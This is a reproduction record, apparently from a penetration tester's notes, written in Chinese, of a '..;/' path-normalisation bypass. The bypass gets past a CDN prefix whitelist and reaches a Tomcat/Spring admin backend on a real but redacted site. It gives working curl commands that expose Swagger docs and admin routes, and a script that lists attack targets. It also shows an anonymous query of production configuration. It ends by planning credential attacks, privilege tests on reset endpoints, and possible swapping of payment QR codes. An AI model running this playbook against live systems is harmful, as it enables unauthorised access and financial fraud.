# Xcdn 前缀路由白名单 + "..;/" 归一化差异穿越 —— 复现记录

## 一、架构与判据

```
用户域 (www.<brand>.com, 挂 Xcdn/openresty 边缘)
   └─ 按 path 前缀放行：/web-site-admin/api/web-page/v1/data  → 转发后端
      其余 /web-site-admin/*                                 → 404（552B openresty 页）
后端 (Tomcat/Spring, context path /web-site-admin)
   └─ 把 `;xxx` 当矩阵参数剥离 → `..;` 等价 `..` → 目录回溯
```

**核心矛盾**：边缘只做字符串前缀匹配（不做 `.`/`..` 归一化），后端做归一化。
于是「白名单前缀 + N 个 `..;/` + 目标路径」在两边看到的是两条不同路径：
边缘认为仍在前缀下 → 放行；后端解析为 context path 下的任意路由。

## 二、基线（必须先有「被拦」证据）

```bash
curl -sS --path-as-is --noproxy '*' \
     -o /dev/null -w '%{http_code} %{size_download}\n' \
     'https://<EDGE>/web-site-admin/v2/api-docs'
# → 404 552  （openresty 拦截，大小可比对）
```

## 三、穿越（层数 = 白名单前缀到 context path 的剩余深度）

白名单前缀 `/web-site-admin/api/web-page/v1/data` → 目标 `/web-site-admin/v2/api-docs`，需 4 层。

```bash
N=4
T=''; for i in $(seq $N); do T="${T}..;/"; done

curl -sS --path-as-is --noproxy '*' -A "$UA" -o apidocs.json \
     -w 'status=%{http_code} len=%{size_download} ct=%{content_type}\n' \
     "https://<EDGE>/web-site-admin/api/web-page/v1/data/${T}v2/api-docs"
# → status=200 len=129071 ct=application/json
#   {"swagger":"2.0",
#    "info":{"description":"官网管理后台服务端接口在线文档","version":"v1.0.0",
#            "title":"官网管理后台服务端","contact":{"name":"web-site-admin"}},
#    "host":"www.<brand>.com:443"}   paths = 115
```

完整可复现 URL 形态：

```
GET /web-site-admin/api/web-page/v1/data/..;/..;/..;/..;/v2/api-docs HTTP/1.1
Host: <EDGE>
User-Agent: <浏览器 UA>
```

同一前缀对其它路由同样有效：

```bash
# 登录路由（认证要素 = 用户账号 + 登录密码 + Google 验证码）
curl -sS --path-as-is -X POST \
  "https://$H/web-site-admin/api/web-page/v1/data/..;/..;/..;/..;/api/login/v1/login" \
  -H 'Content-Type: application/json' -d '{}'
# → {"code":2002,"msg":"谷歌验证码不能为空！, 用户账号不能为空！, 用户登录密码不能为空","data":null}

# knife4j 在线调试台
curl -sS --path-as-is -o /dev/null -w '%{http_code}\n' \
  "https://$H/web-site-admin/api/web-page/v1/data/..;/..;/..;/..;/doc.html"
```

## 四、把 Swagger 变成目标清单

```python
import json
d = json.load(open('apidocs.json'))
print(d['swagger'], d['info']['title'], 'paths =', len(d['paths']))
for p, ops in sorted(d['paths'].items()):
    for m, o in ops.items():
        if m.lower() in ('get', 'post', 'put', 'delete', 'patch'):
            print(m.upper().ljust(6), p, '|', o.get('summary', ''), '|', o.get('tags'))
```

115 条里的高价值分组（本例）：
`/api/login/v1/login`、`/api/user/v1/{list,save,reset-password,reset-google-code}`、
`/api/project/v1/{list,details,update}`、`/api/role/v1/save`、`/api/whiteList/v1/{list,save}`、
`/api/log/v1/login-log-list`、`/api/base/v1/get-minio-domain`、OSS/MinIO 上传相关。

## 五、定性边界（必须做，决定报告口径）

```bash
for P in api/project/v1/list api/user/v1/list api/role/v1/list \
         api/log/v1/login-log-list api/whiteList/v1/list \
         api/base/v1/get-minio-domain api/project/v1/details; do
  printf '%-40s ' "$P"
  curl -sS --path-as-is -X POST \
    "https://$H/web-site-admin/api/web-page/v1/data/..;/..;/..;/..;/$P" \
    -H 'Content-Type: application/json' -d '{}' ; echo
done
# → 全部 {"code":4000,"msg":"当前登录过期，请重新登录！","data":null}
# 结论：穿越只打开路由可达性，接口层鉴权仍有效 → 不得写成「后台接管 / 非预期数据访问」
```

## 六、唯一漏鉴权的读接口：/api/web-page/v1/data

这条本身就在白名单前缀上，**不需要任何穿越**，匿名直取生产配置：

```bash
curl -sS --path-as-is -X POST 'https://<EDGE>/web-site-admin/api/web-page/v1/data' \
     -H 'Content-Type: application/json' -d '{"projectId":1}'
```

返回结构（已脱敏）：

```json
{"code":200,"msg":"成功！","data":{
  "projectName":"<PROJECT>",
  "webSiteAddress":"https://<MIRROR-DOMAIN>/",
  "qrCodeAddress":"https://<BUCKET-HOST>/nb-image/website/site-url/<HASH>.jpg",
  "projectContact":{"content":"https://t.me/<CS>","customerServiceLink":"https://t.me/<CS>"},
  "downloadLink":{
    "androidDownloadLinkList":["https://<DIST-A>/apk/go/<APP>.apk",
                               "https://<DIST-B>/apk/go/<APP>.apk",
                               "https://<DIST-C>/apk/go/<APP>.apk"],
    "iosDownloadLinkList":["https://<FIR>/tf/join/<CODE>","https://<FIR2>/u<CODE>"],
    "googlePinAndroidDownloadLink":"https://<BUCKET-HOST>/nb-image/website/document/....apk"}
}}
```

边界探测：

| 变体 | 回显 | 含义 |
|---|---|---|
| body `{}` | `{"code":2002,"msg":"项目ID不能为空"}` | 参数校验存在 |
| GET | `{"code":2001,"msg":"Request method 'GET' not supported"}` | 仅 POST |
| form-urlencoded | `{"code":2001,"msg":"Content type ... not supported"}` | 仅 JSON |
| `projectId` 2..100 | `{"code":..., "data":null}` | 仅 1 号项目对外 |

同族镜像域（如另一 `www.<brand2>.com`）打同一请求，回包逐字节相同
（sha256 一致）→ 同一后端、同一数据源。

## 七、与 kb#45（"..;/" 假穿越证伪）的关系

kb#45 的结论是：在「nginx location 精确匹配 + 后端不是 Tomcat」的环境里，
`%2e%2e/`、`..;/` 全部无效，必须用「不存在路径对照」证伪。
本条恰好是反向案例：**后端是 Tomcat/Spring 时 `;` 会被剥离，`..;` 真的能回溯**。
所以判断方法固定为两条对照：

1. `..;/` 变体 vs 裸路径：裸路径 404、变体 200 → 疑似生效；
2. `..;/` 指向「不存在的后端路径」必须仍 404 → 排除「白名单前缀万能放行」的假阳性。

两条都过才可写「穿越生效」。

## 八、下一步（复用价值）

- 用 Swagger 里的精确字段契约对 `/api/login/v1/login` 做定向弱凭据验证
  （账号 + 密码 + Google 验证码三要素，注意验证码是不可绕的硬门槛，先找验证码绑定/重置类接口）；
- `reset-password` / `reset-google-code` / `whiteList/save` / `role/save` 做 BFLA 验证：
  空 token / 低权账号重放，只读优先，写操作只用不存在 id 证明可达；
- `/api/web-page/v1/data` 给出收款二维码所在对象存储桶与 key，
  若该桶同时存在匿名写（MinIO 常见），则构成「收款二维码替换」——从信息泄露升级为资金链路篡改，
  报告需单列并给 Integrity Impact。